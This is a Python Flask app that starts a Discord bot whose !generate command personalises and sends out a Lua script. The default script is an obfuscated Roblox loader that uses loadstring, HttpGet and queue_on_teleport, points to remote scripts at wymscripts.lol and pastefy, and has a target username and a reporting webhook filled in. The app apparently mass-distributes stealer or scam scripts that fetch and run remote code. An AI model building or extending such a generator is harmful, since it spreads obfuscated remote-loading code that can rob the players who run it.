from flask import Flask, render_template_string, request, jsonify
import discord
from discord.ext import commands
import threading
import asyncio
import time

app = Flask(__name__)

bot = None
bot_thread = None

HTML_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Discord Bot Launcher</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Segoe UI', sans-serif;
            background: #0d1117;
            color: #c9d1d9;
            min-height: 100vh;
        }
        .container { max-width: 680px; margin: 0 auto; padding: 40px 20px; }
        h1 { text-align: center; font-size: 28px; color: #58a6ff; margin-bottom: 6px; }
        .subtitle { text-align: center; color: #8b949e; font-size: 14px; margin-bottom: 30px; }
        
        .card {
            background: #161b22;
            border: 1px solid #30363d;
            border-radius: 12px;
            padding: 24px;
            margin-bottom: 20px;
        }
        .card-title { font-size: 16px; font-weight: 600; color: #f0f6fc; margin-bottom: 16px; }
        
        .form-group { margin-bottom: 16px; }
        label { display: block; font-size: 13px; font-weight: 500; color: #8b949e; margin-bottom: 6px; }
        input, textarea {
            width: 100%; padding: 10px 12px; border-radius: 8px;
            border: 1px solid #30363d; background: #0d1117; color: #c9d1d9;
            font-size: 14px; outline: none; transition: border 0.2s;
            font-family: inherit;
        }
        input:focus, textarea:focus { border-color: #58a6ff; }
        textarea { font-family: 'Courier New', monospace; font-size: 13px; resize: vertical; min-height: 200px; }
        
        .btn {
            width: 100%; padding: 12px; border: none; border-radius: 8px;
            font-size: 15px; font-weight: 600; cursor: pointer; transition: 0.2s;
        }
        .btn-start { background: #238636; color: #fff; }
        .btn-start:hover { background: #2ea043; }
        .btn-stop { background: #da3633; color: #fff; }
        .btn-stop:hover { background: #f85149; }
        .btn:disabled { opacity: 0.5; cursor: not-allowed; }
        
        .status-box {
            display: flex; align-items: center; gap: 10px; padding: 12px 16px;
            border-radius: 8px; font-size: 14px; margin-top: 12px;
        }
        .status-offline { background: rgba(218,54,51,0.12); color: #f85149; border: 1px solid rgba(218,54,51,0.25); }
        .status-online { background: rgba(35,134,54,0.12); color: #3fb950; border: 1px solid rgba(35,134,54,0.25); }
        .status-starting { background: rgba(88,166,255,0.12); color: #58a6ff; border: 1px solid rgba(88,166,255,0.25); }
        
        .dot {
            width: 12px; height: 12px; border-radius: 50%; flex-shrink: 0;
        }
        .dot-offline { background: #f85149; }
        .dot-online { background: #3fb950; }
        .dot-starting { background: #58a6ff; animation: pulse 1s infinite; }
        
        @keyframes pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.3; } }

        .log-box {
            background: #0d1117; border: 1px solid #30363d; border-radius: 8px;
            padding: 12px; height: 160px; overflow-y: auto; font-family: 'Courier New', monospace;
            font-size: 12px; color: #8b949e; margin-top: 12px; display: none;
        }
        .log-box div { padding: 3px 0; border-bottom: 1px solid #161b22; }
        .log-info { color: #58a6ff; }
        .log-success { color: #3fb950; }
        .log-error { color: #f85149; }
        
        .info-grid {
            display: grid; grid-template-columns: 1fr 1fr; gap: 12px; margin-top: 16px;
        }
        .info-item {
            background: #0d1117; border: 1px solid #30363d; border-radius: 8px;
            padding: 12px; text-align: center;
        }
        .info-label { font-size: 11px; color: #8b949e; text-transform: uppercase; letter-spacing: 0.5px; }
        .info-value { font-size: 16px; font-weight: 600; color: #f0f6fc; margin-top: 4px; }
        
        .command-box {
            background: #0d1117; border: 1px solid #30363d; border-radius: 8px;
            padding: 14px; font-family: 'Courier New', monospace; font-size: 14px;
            color: #58a6ff; margin-top: 12px; text-align: center;
        }
        .footer { text-align: center; margin-top: 30px; font-size: 12px; color: #484f58; }
    </style>
</head>
<body>
<div class="container">
    <h1>🤖 Discord Bot Launcher</h1>
    <p class="subtitle">Paste your token and script → Start the bot → Use !generate on Discord</p>

    <div class="card">
        <div class="card-title">🔑 Bot Token</div>
        <div class="form-group">
            <input type="password" id="tokenInput" placeholder="Paste your Discord bot token here...">
        </div>
    </div>

    <div class="card">
        <div class="card-title">📜 Lua Script (this will be returned by !generate)</div>
        <div class="form-group">
            <textarea id="scriptInput" placeholder="Paste your Lua script here...">-- Generated Script
-- Username: placeholder
-- Webhook: placeholder
-- Ping Everyone: Disabled

local Constants = {
    [1] = "bF1", [2] = "pcall", [3] = "Wi1nLe76MrOEwg", [4] = "char",
    [5] = "tostring", [7] = ":(%d*):", [8] = "IFEoFO27SyuAD",
    [10] = "random", [11] = "string", [13] = "l1", [14] = "gsub",
    [16] = "ADDCXH6593xYY", [17] = "__gc", [18] = "error",
    [19] = "tonumber", [20] = "OJ6bXR1CKIxgtf", [21] = "loadstring",
    [22] = "__len", [23] = "EMUzCZyIbmlC", [25] = "7OZn3",
    [26] = "HttpGet", [27] = "queue_on_teleport", [29] = "table",
    [30] = "__index", [31] = "math", [32] = "U27lc9hJx2OQ6k",
    [33] = "S2ytLeFZYRhNg", [35] = "JnMxgupYjY26f", [36] = "byte",
    [38] = "game", [39] = "setmetatable", [40] = "remove",
    [41] = "vcFDapUylsQA", [42] = "PeoIUjMU45pHck", [43] = "YWF",
    [44] = "VdlFCLPesieppl", [47] = "concat", [48] = "l2",
    [49] = "Tamper Detected!", [50] = "floor", [51] = "__metatable",
    [52] = "task", [53] = "unpack", [54] = "gmatch", [56] = "len",
    [58] = "jpvvHK5MQO0Zk", [59] = "xCbSAFOob7qs1", [60] = "_G",
    [61] = ":", [62] = "DF8HfOl1zrYh",
}

Username = "USERNAME_HERE"
webhook = "WEBHOOK_HERE"
PingEveryone = false

local spawn = task.spawn(function(...)
    -- URL: https://wymscripts.lol/public/gag2.lua
end)

local spawn2 = task.spawn(function(...)
    -- URL: https://pastefy.app/ma2myNCW/raw
end)</textarea>
        </div>
    </div>

    <div class="card">
        <button class="btn btn-start" id="startBtn" onclick="startBot()">▶️ Start Bot</button>
        <button class="btn btn-stop" id="stopBtn" onclick="stopBot()" style="display:none; margin-top:8px;">⏹️ Stop Bot</button>
        <div id="statusArea"></div>
        <div class="log-box" id="logArea"></div>
    </div>

    <div class="card" id="infoCard" style="display:none;">
        <div class="card-title">📊 Bot Status</div>
        <div class="info-grid">
            <div class="info-item">
                <div class="info-label">Status</div>
                <div class="info-value" id="botStatusValue" style="color:#3fb950;">Online</div>
            </div>
            <div class="info-item">
                <div class="info-label">Bot Name</div>
                <div class="info-value" id="botNameValue">---</div>
            </div>
        </div>
        <div style="margin-top:16px;">
            <div class="card-title">💬 Discord Command</div>
            <div class="command-box">
                !generate &lt;username&gt; &lt;webhook_url&gt; &lt;yes/no&gt;
            </div>
            <p style="color:#8b949e; font-size:12px; margin-top:8px; text-align:center;">
                The bot will replace USERNAME_HERE and WEBHOOK_HERE in your script with the values you provide.
            </p>
        </div>
    </div>

    <div class="footer">Discord Bot Launcher</div>
</div>

<script>
let botOnline = false;

function addLog(msg, type = 'info') {
    const logArea = document.getElementById('logArea');
    logArea.style.display = 'block';
    const div = document.createElement('div');
    div.className = 'log-' + type;
    const time = new Date().toLocaleTimeString();
    div.textContent = '[' + time + '] ' + msg;
    logArea.appendChild(div);
    logArea.scrollTop = logArea.scrollHeight;
}

function startBot() {
    const token = document.getElementById('tokenInput').value.trim();
    const script = document.getElementById('scriptInput').value;
    const startBtn = document.getElementById('startBtn');
    const stopBtn = document.getElementById('stopBtn');
    const statusArea = document.getElementById('statusArea');

    if (!token) {
        statusArea.innerHTML = '<div class="status-box status-offline"><div class="dot dot-offline"></div> Please enter a bot token</div>';
        return;
    }
    if (!script) {
        statusArea.innerHTML = '<div class="status-box status-offline"><div class="dot dot-offline"></div> Please paste a script</div>';
        return;
    }

    startBtn.disabled = true;
    startBtn.textContent = '⏳ Starting...';
    statusArea.innerHTML = '<div class="status-box status-starting"><div class="dot dot-starting"></div> Connecting to Discord...</div>';
    document.getElementById('logArea').style.display = 'block';
    document.getElementById('logArea').innerHTML = '';
    addLog('Starting bot...', 'info');

    fetch('/start_bot', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ token: token, script: script })
    })
    .then(res => res.json())
    .then(data => {
        if (data.success) {
            botOnline = true;
            statusArea.innerHTML = '<div class="status-box status-online"><div class="dot dot-online"></div> ✅ Bot is online as <strong>' + data.username + '</strong></div>';
            startBtn.textContent = '▶️ Start Bot';
            startBtn.style.display = 'none';
            stopBtn.style.display = 'block';
            document.getElementById('infoCard').style.display = 'block';
            document.getElementById('botNameValue').textContent = data.username;
            addLog('Bot logged in successfully as ' + data.username, 'success');
        } else {
            statusArea.innerHTML = '<div class="status-box status-offline"><div class="dot dot-offline"></div> ❌ ' + data.error + '</div>';
            startBtn.disabled = false;
            startBtn.textContent = '▶️ Start Bot';
            addLog('Error: ' + data.error, 'error');
        }
    })
    .catch(err => {
        statusArea.innerHTML = '<div class="status-box status-offline"><div class="dot dot-offline"></div> ❌ Connection error</div>';
        startBtn.disabled = false;
        startBtn.textContent = '▶️ Start Bot';
        addLog('Connection failed', 'error');
    });
}

function stopBot() {
    const startBtn = document.getElementById('startBtn');
    const stopBtn = document.getElementById('stopBtn');
    const statusArea = document.getElementById('statusArea');

    stopBtn.disabled = true;
    stopBtn.textContent = '⏹️ Stopping...';
    addLog('Stopping bot...', 'info');

    fetch('/stop_bot', { method: 'POST' })
    .then(res => res.json())
    .then(data => {
        botOnline = false;
        statusArea.innerHTML = '<div class="status-box status-offline"><div class="dot dot-offline"></div> Bot stopped</div>';
        startBtn.style.display = 'block';
        startBtn.disabled = false;
        stopBtn.style.display = 'none';
        stopBtn.disabled = false;
        stopBtn.textContent = '⏹️ Stop Bot';
        document.getElementById('infoCard').style.display = 'none';
        addLog('Bot stopped', 'info');
    });
}
</script>
</body>
</html>
"""

app = Flask(__name__)
bot = None
stored_script = ""
bot_username = ""

@app.route('/')
def index():
    return render_template_string(HTML_PAGE)

@app.route('/start_bot', methods=['POST'])
def start_bot():
    global bot, stored_script, bot_username
    
    data = request.get_json()
    token = data.get('token', '').strip()
    script = data.get('script', '')
    stored_script = script

    if not token:
        return jsonify({'success': False, 'error': 'No token provided'})
    if not script:
        return jsonify({'success': False, 'error': 'No script provided'})

    # Stop existing bot
    if bot and hasattr(bot, 'is_ready') and bot.is_ready():
        asyncio.run_coroutine_threadsafe(bot.close(), bot.loop)
        time.sleep(1)

    intents = discord.Intents.default()
    intents.message_content = True
    bot = commands.Bot(command_prefix="!", intents=intents, help_command=None)

    @bot.event
    async def on_ready():
        print(f"Bot online: {bot.user}")

    @bot.command(name="generate")
    async def gen_script(ctx, username: str = None, webhook_url: str = None, ping: str = "no"):
        if not username or not webhook_url:
            await ctx.send("Usage: `!generate <username> <webhook_url> <yes/no>`")
            return
        
        ping_lower = ping.lower()
        if ping_lower not in ["yes", "no"]:
            await ctx.send("❌ Ping must be 'yes' or 'no'. Example: `!generate MyUser https://discord.com/api/webhooks/... yes`")
            return

        # Replace placeholders in the stored script
        output_script = stored_script.replace("USERNAME_HERE", username)
        output_script = output_script.replace("WEBHOOK_HERE", webhook_url)
        
        if ping_lower == "yes":
            output_script = output_script.replace("PingEveryone = false", "PingEveryone = true")
            output_script = output_script.replace("-- Ping Everyone: Disabled", "-- Ping Everyone: Enabled")
        else:
            output_script = output_script.replace("PingEveryone = true", "PingEveryone = false")
            output_script = output_script.replace("-- Ping Everyone: Enabled", "-- Ping Everyone: Disabled")

        try:
            await ctx.author.send(f"```lua\n{output_script}\n```")
            await ctx.send(f"✅ {ctx.author.mention}, check your DMs!")
        except discord.Forbidden:
            for i in range(0, len(output_script), 1900):
                await ctx.send(f"```lua\n{output_script[i:i+1900]}\n```")

    def run_bot():
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        try:
            loop.run_until_complete(bot.start(token))
        except discord.LoginFailure:
            bot._error = "Invalid token. Check your bot token."
        except Exception as e:
            bot._error = str(e)
        finally:
            loop.close()

    thread = threading.Thread(target=run_bot, daemon=True)
    thread.start()
    time.sleep(3)

    if hasattr(bot, '_error'):
        err = bot._error
        del bot._error
        return jsonify({'success': False, 'error': err})

    if bot.is_ready():
        bot_username = str(bot.user)
        return jsonify({'success': True, 'username': bot_username})
    else:
        return jsonify({'success': False, 'error': 'Bot failed to connect. Check your token.'})

@app.route('/stop_bot', methods=['POST'])
def stop_bot():
    global bot
    if bot and hasattr(bot, 'is_ready') and bot.is_ready():
        asyncio.run_coroutine_threadsafe(bot.close(), bot.loop)
        time.sleep(1)
    return jsonify({'success': True})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080, debug=False)
